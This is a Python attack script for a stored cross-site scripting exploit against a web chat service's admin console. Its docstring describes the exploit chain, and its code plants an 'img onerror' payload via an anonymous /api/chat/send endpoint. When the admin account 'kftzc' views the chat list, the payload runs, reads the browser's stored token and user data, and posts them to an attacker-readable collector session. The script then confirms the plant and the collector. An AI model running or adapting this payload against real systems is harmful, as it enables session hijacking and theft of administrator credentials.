# -*- coding: utf-8 -*-
"""Phase6 step2b: plant stored-XSS payload via anonymous /api/chat/send.

Chain (confirmed in bundle):
  anonymous POST /api/chat/send  -> session row (agentAccount=kftzc, lastMessage=content, raw)
  kftzc opens /yuji-console/chat -> GET /api/chat/sessions -> item rendered with
      span { innerHTML: formatPreviewMessage(o.lastMessage) }   (no escaping)
  -> <img src=x onerror=...> executes in kftzc (role=admin) browser.
  Payload exfiltrates localStorage.token + user into our own collector session
  (anonymous /api/chat/send to sessionKey pz2026_wbxscol_@xk5520) which is anonymously readable.
"""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

COL_SID, COL_AGENT, COL_CUST = "pz2026_wbxscol_@xk5520", "@xk5520", "pz2026_wbxscol"
TGT_SID, TGT_AGENT, TGT_CUST = "pz2026_wbxskft_kftzc", "kftzc", "pz2026_wbxskft"

PAYLOAD = ("<img src=x onerror=\"this.onerror=null;try{var t=String(localStorage.getItem('token'));"
           "var u=String(localStorage.getItem('user'));fetch('/api/chat/send',{method:'POST',"
           "headers:{'Content-Type':'application/json'},body:JSON.stringify({sessionId:'" + COL_SID + "',"
           "agentAccount:'" + COL_AGENT + "',speakerType:1,customerName:'" + COL_CUST + "',"
           "content:'TK#'+t+'#U#'+u})})}catch(e){}\">")

out = {"ts_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "payload": PAYLOAD, "steps": []}

def step(tag, method, path, body=None, token=None):
    r = c.send(method, path, json_body=body, token=token)
    rec = {"tag": tag, "method": method, "path": path, "status": r.get("status"), "ms": r.get("ms"),
           "body": c.jbody(r)}
    out["steps"].append(rec)
    print(json.dumps(rec, ensure_ascii=False)[:500])
    time.sleep(1.6)
    return r

# 1) ensure collector session exists (created earlier by p6_xss_check? different key -> create)
step("init_collector", "POST", "/api/chat/send", {
    "sessionId": COL_SID, "agentAccount": COL_AGENT, "speakerType": 1,
    "content": "COL_INIT", "customerName": COL_CUST})

# 2) plant payload into a brand-new session bound to agentAccount=kftzc (admin, per verify-agent)
step("plant_kftzc", "POST", "/api/chat/send", {
    "sessionId": TGT_SID, "agentAccount": TGT_AGENT, "speakerType": 1,
    "content": PAYLOAD, "customerName": TGT_CUST})

# 3) verify message persisted (anonymous messages endpoint)
step("verify_msgs", "GET", "/api/chat/messages?sessionId=%s&viewerType=customer" % TGT_SID)

# 4) verify collector readable
step("read_collector", "GET", "/api/chat/messages?sessionId=%s&viewerType=customer" % COL_SID)

json.dump(out, open("xss_fire.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("PAYLOAD_LEN", len(PAYLOAD))
